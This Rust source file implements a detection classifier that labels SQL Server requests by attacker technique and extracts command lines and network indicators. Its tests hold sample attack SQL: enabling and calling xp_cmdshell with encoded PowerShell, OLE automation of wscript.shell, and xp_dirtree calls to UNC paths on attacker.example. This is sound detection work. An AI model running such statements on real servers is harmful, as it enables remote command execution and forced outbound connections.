//! Classification of statements as neutral facts, from a pattern table.
//!
//! The table ([`ClassifierRules`]) is a descriptor: the shipped one
//! (`descriptors/sql-heuristics.yaml`, [`ClassifierRules::shipped`]) lists well-known attacker
//! procedures and statement shapes and is a set of **heuristics**. A fact says "this request
//! names `xp_cmdshell` with this argument"; it never says anything ran. Command lines found in
//! arguments are extracted as raw strings for telemetry and are never executed.

use serde::{Deserialize, Serialize};

use super::lexer::{Kind, Token, lex};

/// Category of a fact.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Category {
    /// Version queries.
    VersionQuery,
    /// Configuration queries.
    ConfigurationQuery,
    /// Login enumeration.
    LoginEnumeration,
    /// Role and permission enumeration.
    RoleEnumeration,
    /// Linked-server enumeration.
    LinkedServerEnumeration,
    /// Database and table enumeration.
    DatabaseEnumeration,
    /// Enabling a command-execution feature.
    CommandExecutionEnable,
    /// Calling a command-execution procedure.
    CommandExecution,
    /// Automation (OLE) procedures.
    AutomationProcedure,
    /// File system procedures.
    FileProcedure,
    /// Registry procedures.
    RegistryProcedure,
    /// Loading assemblies.
    AssemblyLoading,
    /// Loading extended procedures.
    ExtendedProcedureLoading,
    /// Bulk operations.
    BulkOperation,
    /// Agent job creation.
    JobCreation,
    /// Primitives that make the server open a connection.
    OutboundConnection,
    /// Impersonation.
    Impersonation,
    /// Privilege changes.
    PrivilegeChange,
    /// Account creation or password change.
    AccountChange,
}

/// How a rule recognises a statement.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case", deny_unknown_fields)]
pub enum Matcher {
    /// A procedure call (`EXEC name …`, a bare call at batch start, or an RPC), compared on
    /// the last part of the name, without case.
    Procedure(Vec<String>),
    /// A function call: a name followed by `(`.
    Function(Vec<String>),
    /// Any identifier or variable with this name (last part).
    AnyIdentifier(Vec<String>),
    /// A sequence of consecutive words.
    Keywords(Vec<String>),
    /// `sp_configure` with this option as first argument (case and spacing ignored).
    ConfigureOption(Vec<String>),
    /// A string literal containing this text (case ignored).
    StringContains(Vec<String>),
}

/// What to extract when a rule matches.
#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Extract {
    /// The command argument of the matched call: a `@command`/`@cmd` named argument, else the
    /// first string argument. Goes to `command_lines`.
    CommandArgument,
    /// Every string argument of the matched call. Goes to `command_lines`.
    StringArguments,
    /// UNC paths (`\\host\share`) in string literals. Goes to `indicators`.
    UncPaths,
    /// String arguments of `OPENROWSET`, `OPENDATASOURCE`, `OPENQUERY`. Goes to `indicators`.
    ConnectionStrings,
    /// URLs (`http://`, `https://`, `ftp://`) in string literals. Goes to `indicators`.
    Urls,
}

/// One rule.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct Rule {
    /// Identifier.
    pub id: String,
    /// Category of the fact.
    pub category: Category,
    /// The rule matches if any matcher does.
    pub any: Vec<Matcher>,
    /// Extraction.
    #[serde(default)]
    pub extract: Vec<Extract>,
}

/// A classification table.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ClassifierRules {
    /// Free-form note on the provenance of the table.
    pub note: String,
    /// Rules, in order.
    pub rules: Vec<Rule>,
    /// Most tokens examined per request.
    pub max_tokens: usize,
    /// Most nested dynamic-SQL levels (`EXEC('…')`) examined.
    pub max_depth: usize,
    /// Longest extracted string, in characters.
    pub max_extract_chars: usize,
}

/// A table that fails to load.
#[derive(Clone, Debug, PartialEq, Eq, thiserror::Error)]
#[error("invalid classifier rules: {0}")]
pub struct RulesError(pub String);

const SHIPPED: &str = include_str!("../../descriptors/sql-heuristics.yaml");

impl ClassifierRules {
    /// Parses a YAML table.
    pub fn from_yaml(text: &str) -> Result<Self, RulesError> {
        let r: Self = crate::yaml::from_str(text).map_err(|e| RulesError(e.to_string()))?;
        r.validate()?;
        Ok(r)
    }

    /// The shipped heuristic table.
    pub fn shipped() -> Result<Self, RulesError> {
        Self::from_yaml(SHIPPED)
    }

    /// Checks the table.
    pub fn validate(&self) -> Result<(), RulesError> {
        if self.max_tokens == 0 || self.max_extract_chars == 0 {
            return Err(RulesError("limits must be > 0".into()));
        }
        for r in &self.rules {
            if r.any.is_empty() {
                return Err(RulesError(format!("rule {} has no matcher", r.id)));
            }
        }
        Ok(())
    }
}

/// A neutral fact about a request.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct Fact {
    /// Rule identifier.
    pub rule: String,
    /// Category.
    pub category: Category,
    /// What matched (procedure, function, keyword sequence…).
    pub matched: String,
    /// Command lines found in arguments (raw, never run).
    pub command_lines: Vec<String>,
    /// Indicators found (UNC paths, connection strings, URLs).
    pub indicators: Vec<String>,
}

/// An argument of a procedure call.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct CallArg {
    /// `@name` for named arguments.
    pub name: Option<String>,
    /// Value text (string content for strings).
    pub value: String,
    /// The value is a string literal.
    pub is_string: bool,
}

/// A procedure call found in a request.
#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
pub struct ProcCall {
    /// Last part of the name, upper case.
    pub name: String,
    /// Full name as written.
    pub full_name: String,
    /// Arguments.
    pub args: Vec<CallArg>,
}

const STATEMENT_WORDS: &[&str] = &[
    "SELECT",
    "INSERT",
    "UPDATE",
    "DELETE",
    "EXEC",
    "EXECUTE",
    "DECLARE",
    "SET",
    "IF",
    "ELSE",
    "BEGIN",
    "END",
    "CREATE",
    "ALTER",
    "DROP",
    "USE",
    "GO",
    "RECONFIGURE",
    "PRINT",
    "WHILE",
    "RETURN",
    "GRANT",
    "REVOKE",
    "DENY",
    "BULK",
    "WITH",
    "TRUNCATE",
    "MERGE",
    "OPEN",
    "FETCH",
    "CLOSE",
    "DEALLOCATE",
    "COMMIT",
    "ROLLBACK",
    "SAVE",
    "RAISERROR",
    "THROW",
    "WAITFOR",
    "KILL",
    "BACKUP",
    "RESTORE",
    "DBCC",
    "REVERT",
];

fn is_statement_word(t: &Token) -> bool {
    t.kind == Kind::Word && STATEMENT_WORDS.contains(&t.value.as_str())
}

/// Reads a possibly qualified name at `i`; returns (last part upper, full text, next index).
fn qualified_name(toks: &[Token], mut i: usize) -> Option<(String, String, usize)> {
    let mut full = String::new();
    let mut last;
    loop {
        let t = toks.get(i)?;
        if t.is_name() {
            full.push_str(&t.raw);
            last = Some(t.value.clone());
            i += 1;
            if toks.get(i).is_some_and(|d| d.is_punct('.')) {
                while toks.get(i).is_some_and(|d| d.is_punct('.')) {
                    full.push('.');
                    i += 1;
                }
                continue;
            }
            return last.map(|l| (l, full, i));
        }
        return None;
    }
}

fn call_args(toks: &[Token], mut i: usize) -> Vec<CallArg> {
    let mut args = Vec::new();
    let mut cur_name: Option<String> = None;
    while let Some(t) = toks.get(i) {
        if t.is_punct(';') || is_statement_word(t) {
            break;
        }
        if t.is_punct(',') || t.is_word("OUTPUT") || t.is_word("OUT") {
            i += 1;
            continue;
        }
        if t.kind == Kind::Variable && toks.get(i + 1).is_some_and(|e| e.is_punct('=')) {
            cur_name = Some(t.value.clone());
            i += 2;
            continue;
        }
        let (value, is_string) = match t.kind {
            Kind::String => (t.value.clone(), true),
            _ => (t.raw.clone(), false),
        };
        args.push(CallArg {
            name: cur_name.take(),
            value,
            is_string,
        });
        i += 1;
        if args.len() >= 256 {
            break;
        }
    }
    args
}

/// Finds procedure calls in a token list.
pub fn find_calls(toks: &[Token]) -> Vec<ProcCall> {
    let mut calls = Vec::new();
    let mut i = 0;
    while i < toks.len() {
        let t = &toks[i];
        let at_start = i == 0 || toks[i - 1].is_punct(';');
        let exec = t.is_word("EXEC") || t.is_word("EXECUTE");
        let start = if exec {
            let mut j = i + 1;
            // EXEC @ret = proc
            if toks.get(j).is_some_and(|v| v.kind == Kind::Variable)
                && toks.get(j + 1).is_some_and(|e| e.is_punct('='))
            {
                j += 2;
            }
            Some(j)
        } else if at_start && t.kind == Kind::Word && !is_statement_word(t) {
            Some(i)
        } else {
            None
        };
        if let Some(j) = start
            && let Some((name, full_name, next)) = qualified_name(toks, j)
        {
            calls.push(ProcCall {
                name,
                full_name,
                args: call_args(toks, next),
            });
            i = next;
            continue;
        }
        i += 1;
    }
    calls
}

/// Dynamic SQL in `EXEC('…' + '…')`: the concatenated string literals.
fn dynamic_sql(toks: &[Token]) -> Vec<String> {
    let mut out = Vec::new();
    let mut i = 0;
    while i < toks.len() {
        if (toks[i].is_word("EXEC") || toks[i].is_word("EXECUTE"))
            && toks.get(i + 1).is_some_and(|p| p.is_punct('('))
        {
            let mut s = String::new();
            let mut j = i + 2;
            while let Some(t) = toks.get(j) {
                if t.is_punct(')') {
                    break;
                }
                if t.kind == Kind::String {
                    s.push_str(&t.value);
                }
                j += 1;
            }
            if !s.is_empty() {
                out.push(s);
            }
            i = j;
        }
        i += 1;
    }
    out
}

/// The statement string passed to `sp_executesql` (`@stmt` or the first argument).
fn executesql_statement(c: &ProcCall) -> Option<String> {
    if !c.name.eq_ignore_ascii_case("SP_EXECUTESQL") {
        return None;
    }
    c.args
        .iter()
        .find(|a| {
            a.name
                .as_deref()
                .is_some_and(|n| n.eq_ignore_ascii_case("@STMT"))
        })
        .or_else(|| c.args.first().filter(|a| a.name.is_none()))
        .filter(|a| a.is_string)
        .map(|a| a.value.clone())
}

/// What a classifier looks at.
#[derive(Clone, Debug, Default)]
pub struct Input<'a> {
    /// Batch or statement text.
    pub text: Option<&'a str>,
    /// Calls known from the protocol (RPC), in addition to those found in the text.
    pub calls: Vec<ProcCall>,
}

fn cap(s: &str, n: usize) -> String {
    s.chars().take(n).collect()
}

fn norm_option(s: &str) -> String {
    s.split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .to_lowercase()
}

struct Scan<'a> {
    toks: &'a [Token],
    calls: Vec<ProcCall>,
}

/// Classifies a request.
pub fn classify(rules: &ClassifierRules, input: &Input<'_>) -> Vec<Fact> {
    let mut scans = Vec::new();
    let mut lexed_store = Vec::new();
    if let Some(text) = input.text {
        let mut pending = vec![(text.to_owned(), 0usize)];
        while let Some((t, depth)) = pending.pop() {
            let l = lex(&t, rules.max_tokens);
            if depth < rules.max_depth {
                for d in dynamic_sql(&l.tokens) {
                    pending.push((d, depth + 1));
                }
                for c in find_calls(&l.tokens) {
                    if let Some(stmt) = executesql_statement(&c) {
                        pending.push((stmt, depth + 1));
                    }
                }
            }
            lexed_store.push(l.tokens);
            if lexed_store.len() > 16 {
                break;
            }
        }
    }
    for toks in &lexed_store {
        scans.push(Scan {
            toks,
            calls: find_calls(toks),
        });
    }
    if !input.calls.is_empty() {
        scans.push(Scan {
            toks: &[],
            calls: input.calls.clone(),
        });
    }
    let mut facts: Vec<Fact> = Vec::new();
    for rule in &rules.rules {
        for scan in &scans {
            if let Some((matched, call)) = match_rule(rule, scan) {
                let mut fact = Fact {
                    rule: rule.id.clone(),
                    category: rule.category,
                    matched,
                    command_lines: Vec::new(),
                    indicators: Vec::new(),
                };
                extract(rules, rule, scan, call, &mut fact);
                if !facts.iter().any(|f| f == &fact) {
                    facts.push(fact);
                }
            }
        }
    }
    facts
}

fn match_rule<'s>(rule: &Rule, scan: &'s Scan<'_>) -> Option<(String, Option<&'s ProcCall>)> {
    for m in &rule.any {
        match m {
            Matcher::Procedure(names) => {
                for c in &scan.calls {
                    if names.iter().any(|n| n.eq_ignore_ascii_case(&c.name)) {
                        return Some((c.full_name.clone(), Some(c)));
                    }
                }
            }
            Matcher::Function(names) => {
                for w in scan.toks.windows(2) {
                    if w[0].is_name()
                        && w[1].is_punct('(')
                        && names.iter().any(|n| n.eq_ignore_ascii_case(&w[0].value))
                    {
                        return Some((w[0].raw.clone(), None));
                    }
                }
            }
            Matcher::AnyIdentifier(names) => {
                for t in scan.toks {
                    if matches!(
                        t.kind,
                        Kind::Word | Kind::Delimited | Kind::Variable | Kind::SystemVariable
                    ) && names.iter().any(|n| n.eq_ignore_ascii_case(&t.value))
                    {
                        return Some((t.raw.clone(), None));
                    }
                }
            }
            Matcher::Keywords(seq) => {
                if !seq.is_empty() {
                    for w in scan.toks.windows(seq.len()) {
                        if w.iter()
                            .zip(seq)
                            .all(|(t, k)| t.kind == Kind::Word && t.value.eq_ignore_ascii_case(k))
                        {
                            return Some((seq.join(" "), None));
                        }
                    }
                }
            }
            Matcher::ConfigureOption(opts) => {
                for c in &scan.calls {
                    if c.name == "SP_CONFIGURE"
                        && let Some(first) = c.args.first()
                    {
                        let v = norm_option(&first.value);
                        if opts.iter().any(|o| norm_option(o) == v) {
                            return Some((format!("sp_configure '{}'", first.value), Some(c)));
                        }
                    }
                }
            }
            Matcher::StringContains(needles) => {
                for t in scan.toks.iter().filter(|t| t.kind == Kind::String) {
                    let v = t.value.to_lowercase();
                    if let Some(n) = needles.iter().find(|n| v.contains(&n.to_lowercase())) {
                        return Some((n.clone(), None));
                    }
                }
                for c in &scan.calls {
                    for a in c.args.iter().filter(|a| a.is_string) {
                        let v = a.value.to_lowercase();
                        if let Some(n) = needles.iter().find(|n| v.contains(&n.to_lowercase())) {
                            return Some((n.clone(), Some(c)));
                        }
                    }
                }
            }
        }
    }
    None
}

fn strings_of(scan: &Scan<'_>) -> Vec<String> {
    let mut v: Vec<String> = scan
        .toks
        .iter()
        .filter(|t| t.kind == Kind::String)
        .map(|t| t.value.clone())
        .collect();
    for c in &scan.calls {
        v.extend(
            c.args
                .iter()
                .filter(|a| a.is_string)
                .map(|a| a.value.clone()),
        );
    }
    v
}

fn extract(
    rules: &ClassifierRules,
    rule: &Rule,
    scan: &Scan<'_>,
    call: Option<&ProcCall>,
    fact: &mut Fact,
) {
    let n = rules.max_extract_chars;
    let push = |v: &mut Vec<String>, s: &str| {
        let s = cap(s, n);
        if !s.is_empty() && !v.contains(&s) && v.len() < 32 {
            v.push(s);
        }
    };
    for e in &rule.extract {
        match e {
            Extract::CommandArgument => {
                if let Some(c) = call {
                    let named = c.args.iter().find(|a| {
                        a.name.as_deref().is_some_and(|n| {
                            matches!(n, "@COMMAND" | "@CMD" | "@COMMAND_STRING" | "@COMMANDLINE")
                        })
                    });
                    let first = c.args.iter().find(|a| a.is_string);
                    if let Some(a) = named.or(first) {
                        push(&mut fact.command_lines, &a.value);
                    }
                }
            }
            Extract::StringArguments => {
                if let Some(c) = call {
                    for a in c.args.iter().filter(|a| a.is_string) {
                        push(&mut fact.command_lines, &a.value);
                    }
                }
            }
            Extract::UncPaths => {
                for s in strings_of(scan) {
                    if let Some(pos) = s.find("\\\\") {
                        let path: String = s[pos..].split_whitespace().next().unwrap_or("").into();
                        push(&mut fact.indicators, &path);
                    }
                }
            }
            Extract::Urls => {
                for s in strings_of(scan) {
                    for scheme in ["http://", "https://", "ftp://"] {
                        let lower = s.to_lowercase();
                        if let Some(pos) = lower.find(scheme) {
                            let url: String = s
                                .get(pos..)
                                .unwrap_or("")
                                .split(|c: char| c.is_whitespace() || c == '\'' || c == '"')
                                .next()
                                .unwrap_or("")
                                .into();
                            push(&mut fact.indicators, &url);
                        }
                    }
                }
            }
            Extract::ConnectionStrings => {
                let toks = scan.toks;
                let mut i = 0;
                while i < toks.len() {
                    let t = &toks[i];
                    if t.kind == Kind::Word
                        && matches!(
                            t.value.as_str(),
                            "OPENROWSET" | "OPENDATASOURCE" | "OPENQUERY"
                        )
                        && toks.get(i + 1).is_some_and(|p| p.is_punct('('))
                    {
                        let mut depth = 0usize;
                        let mut j = i + 1;
                        while let Some(x) = toks.get(j) {
                            if x.is_punct('(') {
                                depth += 1;
                            } else if x.is_punct(')') {
                                depth = depth.saturating_sub(1);
                                if depth == 0 {
                                    break;
                                }
                            } else if x.kind == Kind::String {
                                push(&mut fact.indicators, &x.value);
                            }
                            j += 1;
                        }
                        i = j;
                    }
                    i += 1;
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn rules() -> ClassifierRules {
        ClassifierRules::shipped().expect("shipped rules load")
    }

    fn cats(text: &str) -> Vec<Category> {
        classify(
            &rules(),
            &Input {
                text: Some(text),
                calls: vec![],
            },
        )
        .into_iter()
        .map(|f| f.category)
        .collect()
    }

    #[test]
    fn calls_are_found() {
        let l = lex(
            "EXEC @r = master.dbo.xp_cmdshell @command_string = N'dir c:\\'; sp_who 1",
            100,
        );
        let c = find_calls(&l.tokens);
        assert_eq!(c.len(), 2);
        assert_eq!(c[0].name, "XP_CMDSHELL");
        assert_eq!(c[0].full_name, "master.dbo.xp_cmdshell");
        assert_eq!(c[0].args[0].name.as_deref(), Some("@COMMAND_STRING"));
        assert_eq!(c[1].name, "SP_WHO");
    }

    #[test]
    fn extracts_command_lines() {
        let facts = classify(
            &rules(),
            &Input {
                text: Some("exec master..xp_cmdshell 'powershell -enc AAAA'"),
                calls: vec![],
            },
        );
        let f = facts
            .iter()
            .find(|f| f.category == Category::CommandExecution)
            .expect("command execution fact");
        assert_eq!(f.command_lines, vec!["powershell -enc AAAA".to_string()]);
        let facts = classify(
            &rules(),
            &Input {
                text: Some("EXEC('EXEC xp_cmdshell ''whoami''')"),
                calls: vec![],
            },
        );
        assert!(
            facts
                .iter()
                .any(|f| f.command_lines == vec!["whoami".to_string()])
        );
    }

    #[test]
    fn categories() {
        assert!(cats("select @@version").contains(&Category::VersionQuery));
        assert!(
            cats("EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE")
                .contains(&Category::CommandExecutionEnable)
        );
        assert!(
            cats("exec sp_configure 'show advanced options',1")
                .contains(&Category::ConfigurationQuery)
        );
        assert!(cats("select name from sys.sql_logins").contains(&Category::LoginEnumeration));
        assert!(
            cats("exec xp_dirtree '\\\\198.51.100.7\\share'")
                .contains(&Category::OutboundConnection)
        );
        assert!(cats("CREATE ASSEMBLY x FROM 0x4D5A").contains(&Category::AssemblyLoading));
        assert!(
            cats("declare @o int; exec sp_oacreate 'wscript.shell', @o out")
                .contains(&Category::AutomationProcedure)
        );
        assert!(
            cats(
                "EXEC msdb.dbo.sp_add_jobstep @job_name='j', @subsystem='CmdExec', @command='calc'"
            )
            .contains(&Category::JobCreation)
        );
        assert!(cats("select 1").is_empty());
        let f = classify(
            &rules(),
            &Input {
                text: Some("exec xp_dirtree '\\\\attacker.example\\x'"),
                calls: vec![],
            },
        );
        assert!(f.iter().any(|f| {
            f.indicators
                .contains(&"\\\\attacker.example\\x".to_string())
        }));
    }
}
